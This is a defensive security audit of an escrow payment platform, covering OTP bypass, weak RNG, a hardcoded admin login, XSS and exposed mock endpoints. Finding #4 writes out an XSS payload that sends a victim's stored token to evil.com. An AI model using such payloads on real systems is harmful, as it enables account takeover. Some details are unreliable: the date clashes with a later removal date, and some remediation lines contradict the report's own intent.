# PayGuard Security Audit Report

**Auditor:** Expert application security review (automated code analysis)
**Date:** August 1, 2026
**Scope:** Full codebase — `src/` (.NET 10 backend: PayGuard.Web, PayGuard.AdminApi, PayGuard.Identity, PayGuard.Escrow, PayGuard.Payments, PayGuard.Dispute, PayGuard.Notifications, PayGuard.KYC, PayGuard.Shared), `tests/`, and front-end assets (`wwwroot/app/*.js`, `index.html`, and the React admin under `src/PayGuard.AdminWeb/src`). The vanilla `wwwroot/admin/*.js` files reviewed here were removed 2026-11-07; their findings are retained as history.
**Method:** Static analysis scan for OWASP Top 10 (injection, XSS, path traversal), hardcoded secrets, cryptographic weaknesses, and broken access control, with manual verification of each finding against the actual code path.

---

## Executive Summary

| Severity | Count | Key items |
|----------|-------|-----------|
| **High** | 3 | Predictable password RNG, hardcoded OTP with universal bypass, hardcoded admin bootstrap credential |
| **Medium** | 4 | Unescaped toast XSS, unauthenticated DTMF mock endpoint, CORS wildcard fallback, mock controllers in prod builds |
| **Low** | 4 | Mock-mode `Random` IDs, modulo bias in ID/PIN generators, mock phone RNG |
| **Verified Secure** | 7 | SQL parameterization, webhook HMAC, JWT config, lockout, rate limiting, crypto RNG usage, path traversal |

**Verdict:** The core money-moving paths are well-hardened (parameterized SQL throughout, constant-time webhook signature comparison, JWT secret length enforcement, account lockout + comprehensive rate limiting, cryptographically-secure delivery PINs and Escrow IDs). The exploitable issues are concentrated in **developer/test conveniences that must not ship to production**: a universal OTP bypass, a predictable RNG used for generated user passwords, and mock-mode endpoints.

---

## Remediation Status (August 1, 2026)

| Finding | Status | Notes |
|---------|--------|-------|
| **#1 Predictable password RNG** | ✅ **Fixed** | `GenerateStrongPassword` now uses `RandomNumberGenerator.GetInt32`; regression tests in `tests/PayGuard.AdminApi.Tests/GenerateStrongPasswordTests.cs`. Related mock RNG swaps done in `PaystackClient`, `MockFlowController`, `MockController`. |
| **#2 Hardcoded OTP + universal bypass** | ✅ **Fixed** | `OtpService` generates crypto OTPs (`GetInt32(100_000, 1_000_000)`); the `"1111"` universal code is now gated behind explicit `Otp:AllowMockValidation=true` config (default off; documented in `.env.example` and `appsettings.json`) **AND a per-environment Production gate** — the shortcut is dead in Production even if the flag is misconfigured (`OtpService` compares `IHostEnvironment.EnvironmentName` against `Environments.Production`). Tests in `tests/PayGuard.Identity.Tests/OtpServiceTests.cs` (incl. Production-dead regression). |
| **#3 Hardcoded admin bootstrap** | ✅ **Fixed** | Seed reads `Admin:BootstrapPassword` (documented in `.env.example` + `appsettings.json`); if unset, a strong random password is generated and **logged once at startup** with a change-immediately warning; `MustChangePassword=true` set on the seeded admin. **Enforced:** `JwtService` stamps a `must_change_password` claim, `MustChangePasswordFilter` returns 403 for all admin actions until the password is rotated, and `POST /api/v1/admin/auth/change-password` (admin UI force-change screen) clears the flag and revokes all sessions. |
| **#4 Toast XSS** | ✅ **Fixed** | `showToast` in `index.html` now renders the message via `textContent` (no HTML parsing); the web toast in `app.js` already did. |
| **#5 Unauthenticated DTMF mock** | ✅ **Fixed** | `POST /api/delivery/mock-enter-dtmf` no longer `[AllowAnonymous]` (requires a customer JWT), gated behind `[MockOnly]` (404 in Production unless `Mock:Enabled=true`), and strictly rate-limited via a dedicated `DtmfMock` policy. Route: `POST /api/v1/delivery/mock-enter-dtmf`. |
| **#6 CORS wildcard fallback** | ✅ **Fixed** | Both `Program.cs` files now **fail closed**: `*` is rejected at startup in Production, unset origins deny all cross-origin requests, and explicit origins are pinned (`appsettings.Production.json` + `.env.example`). |
| **#7 Mock controllers in prod** | ✅ **Fixed** | `MockFlowController` (`/api/v1/mock`) and `MockController` (`/api/v1/admin/mock`) carry `[MockOnly]` — 404 in Production unless `Mock:Enabled=true`; startup warning logged when mock endpoints are mounted outside Development/Staging. |
| **#8 Modulo bias** | ✅ **Fixed** | `EscrowIdGenerator` and delivery PIN generation now use `RandomNumberGenerator.GetInt32(0, N)` (internal rejection sampling — unbiased, cannot loop). |

---

## Production Cutover Checklist

Items below cannot be fixed by code alone — complete them before routing real traffic to a production deployment.

1. **Force password rotation for already-seeded admins.** Enforcement is now **live**: `MustChangePasswordFilter` reads the user's current DB flag on every request (not just the token claim), so a flag set after a token was issued blocks that token immediately. For pre-deploy tokens, run the automated revocation:
   - **Recommended:** `bash scripts/revoke-all-sessions.sh --yes --force-rotation` — revokes every session/token in DB + Redis AND sets `MustChangePassword=true` on all Backend admins, so the next admin login is forced through the change-password flow. It also clears `blacklist:user:*`, avoiding the 7-day lockout footgun.
   - **Alternative (no DB/Redis access):** rotate `JWT__SECRET` (`bash scripts/rotate-credentials.sh --yes`) — invalidates every previously-issued token, forcing fresh logins. The next admin login carries the claim and the force-change screen is enforced.
   - **Manual fallback:** have every admin **sign out and sign back in**; pre-deploy tokens expire within `Jwt:ExpiryMinutes` (default 60 min) and the moment an admin re-logs-in the flag is enforced.
   - ⚠️ **Do not** use the admin UI **Revoke Tokens** action alone as the rotation mechanism: it sets `blacklist:user:{userId}` for **7 days**, which would also reject the admin's *next* login (the user-level blacklist is checked on every request by AdminApi JWT validation).
2. **CORS:** do **not** set `Cors__AllowedOrigins__0=*` in the production `.env` — startup **fails closed** on `*` (the app refuses to boot). `appsettings.Production.json` pins `https://app.payguard.com` + `https://admin.payguard.com`; only override with explicit origins.
3. **Admin bootstrap:** set `Admin__BootstrapPassword` in the production `.env` — startup refuses to seed the default admin with a generated (console-logged) password in Production.
4. **Mock endpoints:** do **not** set `Mock__Enabled=true` in production. `/api/mock/*`, `/api/v1/admin/mock/*`, and `/api/delivery/mock-enter-dtmf` return **404** without it. Note: the admin "Mock Mode" UI toggle lives inside a `[MockOnly]` controller, so it is **inert in Production by design**.
5. **OTP:** do **not** set `Otp__AllowMockValidation=true` in production — the universal `1111` code stays disabled **and is enforced dead in code** (Production environment rejects the flag regardless of config).
6. **Secrets:** set `JWT__SECRET` (≥ 32 chars), `NIN_HMAC_SECRET` (≥ 32 chars, stable), `Paystack__SecretKey`, `AuditExport__SigningKey`, `PaymentLink__SigningKey`, and all connection strings. Do not rotate `NIN_HMAC_SECRET` with the routine credential rotation script: changing it invalidates every stored NIN hash. Rotate any values that ever appeared in version control or logs.

---

## Findings

### 1. Predictable Password Generation Using `System.Random` - [Severity: High]
* **Location:** `src/PayGuard.AdminApi/Controllers/AdminController.cs` (Lines `683`-`705`)
* **Impact:** `GenerateStrongPassword()` is used to mint credentials for admin-created/invited users. `new Random()` is seeded from the system clock (default seed), so generated passwords are **predictable** — an attacker who can observe or guess the seed time can compute the exact password for a newly created user account, leading to account takeover of invited users (including other admins).
* **Exploit Scenario:** An authenticated (or compromised) attacker calls `POST /api/v1/admin/users/invite` or observes a user-creation event, records the timestamp, then runs `new Random(timestampSeed)` locally to regenerate the password for the victim account and logs in as them before the invite is claimed.
* **Remediation:** Use `RandomNumberGenerator` (cryptographically secure) instead of `System.Random`. Never use `System.Random` for anything security-sensitive (passwords, tokens, OTPs, PINs).
* **Secure Code Example:**
```csharp
private static string GenerateStrongPassword()
{
    const string upper = "ABCDEFGHJKLMNPQRSTUVWXYZ";
    const string lower = "abcdefghijkmnopqrstuvwxyz";
    const string digits = "23456789";
    const string special = "!@#$%&*()_+-=[]{}|;:,.<>?";
    const string all = upper + lower + digits + special;

    var chars = new char[16];
    chars[0] = upper[RandomNumberGenerator.GetInt32(upper.Length)];
    chars[1] = lower[RandomNumberGenerator.GetInt32(lower.Length)];
    chars[2] = digits[RandomNumberGenerator.GetInt32(digits.Length)];
    chars[3] = special[RandomNumberGenerator.GetInt32(special.Length)];
    for (int i = 4; i < chars.Length; i++)
        chars[i] = all[RandomNumberGenerator.GetInt32(all.Length)];
    return new string(chars);
}
```
**Related (Low):** `src/PayGuard.Payments/Infrastructure/PaystackClient.cs` (Lines `175`, `426`) uses `new Random().Next(100000, 999999)` for mock transfer IDs, and `src/PayGuard.Web/Controllers/MockFlowController.cs` (Line `77`) / `src/PayGuard.AdminApi/Controllers/MockController.cs` (Line `678`) use `new Random().Next(0, 9)` for mock phone numbers. All are mock-only paths, but they should still use `RandomNumberGenerator` so the pattern never leaks into a real flow.

---

### 2. Hardcoded OTP Value + Universal OTP Bypass - [Severity: High]
* **Location:** `src/PayGuard.Identity/Infrastructure/OtpService.cs` (Lines `12`-`27`)
* **Impact:** Two compounding flaws:
  1. `GenerateOtpAsync` always returns the literal OTP `"111111"` (hardcoded).
  2. `ValidateOtpAsync` **accepts `"1111"` as universally valid for any key** and deletes the stored key.
  **There is currently no `IsDevelopment`/environment gate on either behavior** — the bypass is active in any environment the code is deployed to. Any caller of OTP validation — email/phone verification, password reset, step-up authentication — can be bypassed by submitting `1111`, without ever receiving the legitimate OTP. This is a full authentication-control bypass for every flow that uses OTP.
* **Exploit Scenario:** Attacker initiates a password reset for a victim, submits `1111` as the verification code. `ValidateOtpAsync` returns `true`, the victim's password is reset to an attacker-chosen value, and the account is taken over. Works regardless of the actual stored OTP and regardless of whether the SMS/email was ever sent.
* **Remediation:** Generate real OTPs with `RandomNumberGenerator.GetInt32(100_000, 1_000_000)`, remove the universal `"1111"` acceptance (or gate it behind an explicit `IsDevelopment`/mock-mode flag that is provably off in production), and enforce attempt rate-limiting + max-attempt invalidation on validation.
* **Secure Code Example:**
```csharp
public virtual async Task<string> GenerateOtpAsync(string key, TimeSpan expiry)
{
    var otp = RandomNumberGenerator.GetInt32(100_000, 1_000_000).ToString("D6");
    var db = _redis.GetDatabase();
    await db.StringSetAsync($"otp:{key}", otp, expiry);
    return otp;
}

public virtual async Task<bool> ValidateOtpAsync(string key, string otp)
{
    var db = _redis.GetDatabase();
    var stored = await db.StringGetAsync($"otp:{key}");
    if (stored.IsNullOrEmpty || stored != otp) return false; // no universal bypass
    await db.KeyDeleteAsync($"otp:{key}");
    return true;
}
```

---

### 3. Hardcoded Admin Bootstrap Credential - [Severity: High]
* **Location:** `src/PayGuard.AdminApi/Program.cs` (Lines `936`-`938`)
* **Impact:** `SeedDefaultAdminAsync` creates the super-admin account with the literal, publicly-known credentials `admin@payguard.com` / `Admin@123`. If this seed runs in any environment where the default password is not immediately changed, the admin API (full user management, KYC approval, fund release, configuration governance, break-glass access) is exposed to anyone who knows the well-known default.
* **Exploit Scenario:** Attacker hits `POST /api/v1/admin/auth/login` with `admin@payguard.com`/`Admin@123`. If the default was never rotated, they obtain a SuperAdmin JWT and can release escrow funds, approve fraudulently-submitted KYC, and modify kill-switch/config governance settings.
* **Remediation:** Read the bootstrap admin password from configuration/environment (`Admin:BootstrapPassword`) with no hardcoded fallback, and force a password change on first login (`MustChangePassword` is already a field on `ApplicationUser` — set it to `true` for the seeded admin). Consider failing startup if the configured value equals the known default.
* **Secure Code Example:**
```csharp
var adminPassword = builder.Configuration["Admin:BootstrapPassword"]
    ?? throw new InvalidOperationException("Admin:BootstrapPassword must be configured");
// seed user with MustChangePassword = true
existingUser.MustChangePassword = true;
```

---

### 4. Unescaped HTML Injection in Toast Sink - [Severity: Medium]
* **Location:** `index.html` (Lines `2293`-`2308`, `showToast`); also reviewed the legacy `src/PayGuard.AdminApi/wwwroot/admin/admin.js` (removed 2026-11-07) and `src/PayGuard.Web/wwwroot/app/*.js` (many `innerHTML` assignments)
* **Impact:** `showToast(message, ...)` interpolates `message` directly into `innerHTML` with no escaping. If any server response field (error message, user-controlled display name, transaction description, dispute reason) is passed to `toast()`/`showToast()`, an attacker-controlled string is executed as HTML in the victim's session — stored/reflected XSS that can steal JWTs (held in localStorage) and perform account takeover.
* **Exploit Scenario:** A buyer sets a transaction `description` containing `<img src=x onerror="fetch('//evil.com/?c='+localStorage.getItem('token'))">`. If that field ever flows into `showToast()`/`toast()` (e.g., an error message echoing the description), the markup executes and exfiltrates the victim's token. Note: `showToast` is the **confirmed unescaped sink**; the rest of the app uses `esc()`/`escapeHtml()` consistently, but every `innerHTML`/`outerHTML` assignment should be re-audited with a concrete server-field → sink data-flow before relying on it.
* **Remediation:** Always escape interpolated values. The codebase already has `esc()` (`app.js` Line `83`) — use it consistently in **every** string-interpolated `innerHTML`, including `showToast` and the toast in `app.js`. The React admin escapes text by default via JSX. Prefer building DOM nodes with `textContent` for dynamic text.
* **Secure Code Example:**
```javascript
function showToast(message, type) {
  // ...
  const text = document.createElement('span');
  text.textContent = message;               // textContent = no HTML parsing
  toast.appendChild(text);
  container.appendChild(toast);
}
```

---

### 5. Unauthenticated DTMF Verification Endpoint (Mock) - [Severity: Medium]
* **Location:** `src/PayGuard.Web/Controllers/DeliveryController.cs` (Lines `107`-`118`, `MockEnterDtmf`)
* **Impact:** `POST /api/delivery/mock-enter-dtmf` is `[AllowAnonymous]` and lets any caller submit arbitrary DTMF digits against a call SID, driving `VerifyDtmfAsync` — the same verification used to confirm dispatch/delivery. No auth, no per-caller rate limit (global limiter applies only if the endpoint is covered). If reachable in production, an attacker could race legitimate IVR confirmations or test digits against known call SIDs to interfere with delivery verification.
* **Exploit Scenario:** Attacker observes (or guesses) a `callSid` from logs/network and submits repeated DTMF guesses; a successful guess confirms delivery without the seller/buyer's physical PIN, releasing escrow funds early.
* **Remediation:** Gate this endpoint behind `IHostEnvironment.IsDevelopment()`/`IsStaging()` (return 404 in production), add a strict rate limiter, and require the originating provider webhook signature like the real telephony webhook path. The same "mock endpoints must not ship" rule applies to `MockFlowController` and `MockController` (fund/release/dispute mocks).
* **Secure Code Example:**
```csharp
[HttpPost("mock-enter-dtmf")]
[AllowAnonymous]
[EnableRateLimiting("Webhook")]
public async Task<IActionResult> MockEnterDtmf([FromBody] MockDtmfEntryRequest request)
{
    if (!_env.IsDevelopment() && !_env.IsStaging())
        return NotFound();
    // ...
}
```

---

### 6. CORS Wildcard Fallback - [Severity: Medium]
* **Location:** `src/PayGuard.Web/Program.cs` (Lines `205`-`213`)
* **Impact:** When `Cors:AllowedOrigins` is unset (or set to `["*"]`), the policy uses `AllowAnyOrigin().AllowAnyMethod().AllowAnyHeader()` (no credentials). This is safe against credential exfiltration only because `AllowCredentials` is off, but it permits any origin to read responses to authenticated requests the victim is tricked into issuing (CSRF-style read abuse against state-changing GETs) and breaks the least-privilege posture. A misconfiguration adding `AllowCredentials` alongside `*` (a very common error) would be fully exploitable.
* **Exploit Scenario:** With `*` + no credentials, an attacker-hosted page can still drive the victim's browser to `GET` endpoints that have side effects (e.g., `auto-release`) while the victim's token is attached by the app's own fetch layer — CSRF against GET-with-side-effects endpoints.
* **Remediation:** Always set an explicit, non-wildcard `Cors:AllowedOrigins` in every environment, and add CSRF protection (anti-forgery tokens or `SameSite` cookie strategy) for state-changing operations. Fail startup if `*` is configured outside development.
* **Secure Code Example:**
```csharp
var allowedOrigins = builder.Configuration.GetSection("Cors:AllowedOrigins").Get<string[]>()
    ?? throw new InvalidOperationException("Cors:AllowedOrigins must be explicitly configured");
policy.WithOrigins(allowedOrigins).AllowAnyMethod().AllowAnyHeader().AllowCredentials();
```

---

### 7. Mock Controllers Exposed in Production Builds - [Severity: Medium]
* **Location:** `src/PayGuard.Web/Controllers/MockFlowController.cs` (entire controller); `src/PayGuard.AdminApi/Controllers/MockController.cs` (entire controller)
* **Impact:** These `[Authorize]` controllers create/fund/release/refund/dispute escrow transactions, mint mock users with `KYCStatus.Verified` + trust score 70 + escrow IDs, and run the full lifecycle via raw SQL — bypassing the real EscrowService guards (fraud checks, KYC status checks are bypassed only where raw SQL is used directly). Any authenticated user who discovers these routes (e.g., a compromised low-privilege account, or an admin in a demo environment) can fabricate transactions, inflate a counterparty's reputation, and release funds outside the governed flow.
* **Exploit Scenario:** A compromised seller account calls `POST /api/mock/run-all` against a real transaction ID to force `PayoutSettled`/`Refunded` status via raw SQL, moving funds without fraud detection or dispute checks.
* **Remediation:** Compile mock controllers into the production binary (exclude via `#if DEBUG` or project reference), or gate every mock route behind `IHostEnvironment.IsDevelopment() || IsStaging()` returning 404 otherwise. Add an explicit startup warning/log if mock endpoints are mounted outside development.
* **Secure Code Example:**
```csharp
// In Program.cs after building the app:
if (app.Environment.IsProduction())
{
    app.MapGet("/api/mock", () => Results.NotFound());
}
```

---

### 8. Modulo Bias in Escrow ID and Delivery PIN Generation - [Severity: Low]
* **Location:** `src/PayGuard.Shared/Infrastructure/EscrowIdGenerator.cs` (Lines `35`-`40`); `src/PayGuard.Escrow/Infrastructure/DeliveryService.cs` (Lines `116`-`124`)
* **Impact:** Both generators correctly use `RandomNumberGenerator.Fill` (good) but reduce via modulo: `Alphabet[bytes[i] % 30]` and `ToUInt32 % 1_000_000`. Modulo reduction over a non-power-of-two range introduces a small statistical bias (some symbols/values are slightly more likely), which marginally reduces entropy. For Escrow IDs the bias is ~1/256 per char; for 6-digit PINs, values 0–249,999 are marginally over-represented. Not practically exploitable at these sizes, but it's a classic crypto-weakness pattern to correct.
* **Exploit Scenario:** Not realistically exploitable; included for completeness and to prevent the pattern from being copied into higher-stakes generators (e.g., OTPs, payout references).
* **Remediation:** Use rejection sampling (`RandomNumberGenerator.GetInt32(0, alphabet.Length)` already does unbiased rejection internally for `GetInt32(int, int)`).
* **Secure Code Example:**
```csharp
for (int i = 0; i < IdLength; i++)
    chars[i] = Alphabet[RandomNumberGenerator.GetInt32(0, Alphabet.Length)];

// PIN:
return RandomNumberGenerator.GetInt32(0, 1_000_000).ToString("D6");
```

---

## Verified Secure (No Finding)

| Area | Evidence | Verdict |
|------|----------|---------|
| **SQL Injection** | All ~50 `ExecuteSqlRawAsync` call sites use EF parameter placeholders (`{0}`,`{1}`) or static DDL; no string-concatenated user input reaches SQL. `LoadTxnAsync` uses a parameterized `NpgsqlParameter`. | ✅ Safe |
| **Webhook HMAC** | `PaystackPaymentService.cs:491` uses `CryptographicOperations.FixedTimeEquals` for signature comparison; raw body is read before verification (protects against replayed/truncated payloads). | ✅ Safe |
| **JWT Configuration** | `Program.cs:106` enforces `Jwt:Secret.Length >= 32`; HS256; issuer/audience/lifetime/signing-key all validated; `jti` included; role-scoped `scope` claims. | ✅ Safe |
| **Account Lockout** | `Identity/DependencyInjection.cs:37-40` — 5 failed attempts → 15-min lockout, enabled for new users. | ✅ Safe |
| **Rate Limiting** | `Program.cs:216-228` — per-endpoint fixed-window limiters (login 5/min, register 3/min, webhook 100/min, pay-link 20/min, global 200/min), 429 rejection. | ✅ Safe |
| **Crypto RNG** | Delivery PINs and Escrow IDs use `RandomNumberGenerator.Fill`; `EscrowIdGenerator` uses restricted alphabet + checksum. | ✅ Safe (minor bias, see #8) |
| **Path Traversal** | Only `.env` loading with `Path.GetFullPath` on fixed candidates; no user-controlled file paths in file APIs; KYC uploads are not written to disk by the scanned controllers. | ✅ Safe |

> **Note:** "Settlement velocity — exposed on the admin dashboard" in `docs/history/missing.md` means computed in `DashboardService` (`AverageSettlementVelocityHours`); confirm the React admin dashboard (`Dashboard.tsx`) actually displays the field before relying on the dashboard surface.

---

## Audit Checklist Compliance

1. **OWASP Top 10** — SQL injection ✅ mitigated; XSS ⚠️ (#4); Path traversal ✅; broken access control ⚠️ (#5, #7 mock endpoints); security misconfiguration ⚠️ (#6 CORS).
2. **Hardcoded Secrets** — ❌ found (#3 admin credential; test-only keys in `tests/` are acceptable).
3. **Cryptographic Weaknesses** — ❌ found (#1 `System.Random` for passwords, #2 hardcoded OTP, #8 modulo bias). No MD5/SHA1 found in any security path.
4. **Logic Flaws** — ❌ found (#2 OTP universal bypass, #5 unauthenticated DTMF verify, #7 mock lifecycle bypass).
5. **Pattern Matching** — `new Random()` + modulo + `innerHTML` interpolation are the three recurring vulnerable patterns; each is enumerated above.

---

## Recommended Remediation Order

1. **P0 (before prod cutover):** Fix #2 (OTP) — remove universal `1111` bypass and hardcoded OTP; fix #3 (admin bootstrap password) — env-driven + forced change; fix #1 (password RNG) — `RandomNumberGenerator`.
2. **P1 (all closed):** Mock/DTMF endpoints gated to dev/staging or explicit `Mock:Enabled=true` (#5, #7); toast sinks escape via `textContent` (#4); `Cors:AllowedOrigins` pinned and fail-closed (#6). Remaining: enforce `MustChangePassword` claim on tokens issued *before* this change (they still carry the old flag state until re-login — expected).
3. **P2:** Remove modulo bias in generators (#8); swap mock `new Random()` usages for `RandomNumberGenerator` (paystack mock, mock phones).
